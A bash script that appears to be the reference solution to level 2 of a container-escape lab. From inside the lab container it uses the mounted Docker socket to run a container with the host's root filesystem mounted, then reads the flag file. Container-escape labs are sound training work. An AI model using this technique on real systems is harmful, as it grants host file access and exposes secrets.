#!/usr/bin/env bash
# 第 2 关参考解法：用挂进来的 docker.sock，起一个新容器把宿主机 / 挂进去读 flag。
here="$(cd "$(dirname "$0")" && pwd)"
# shellcheck source-path=SCRIPTDIR
# shellcheck source=../../scripts/lib.sh
. "$here/../../scripts/lib.sh"
lab::init_docker
NAME=escape-lab-02
fp="$(lab::flag_path 02)"
captured="$($DOCKER exec "$NAME" sh -c "
  docker run --rm -v /:/hostfs alpine:latest cat /hostfs$fp
")"
echo "抓到：$captured"
lab::check_flag 02 "$captured"
